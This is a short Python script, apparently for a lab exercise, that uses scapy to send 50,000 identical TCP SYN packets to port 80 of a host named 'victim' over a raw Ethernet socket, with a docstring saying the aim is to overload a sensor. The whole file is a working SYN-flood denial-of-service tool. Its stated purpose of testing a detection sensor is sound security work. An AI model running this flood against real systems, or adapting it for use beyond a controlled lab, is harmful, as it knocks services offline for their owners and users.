"""Lab only: 50,000 SYNs to one victim port, to overload the sensor. The target is fixed on purpose."""

import socket

from scapy.all import IP, TCP, Ether, conf, getmacbyip

victim = socket.gethostbyname("victim")
packet = bytes(Ether(dst=getmacbyip(victim)) / IP(dst=victim) / TCP(dport=80, flags="S"))
link = conf.L2socket(iface="eth0")
for _ in range(50_000):
    link.outs.send(packet)
print("sent 50000")
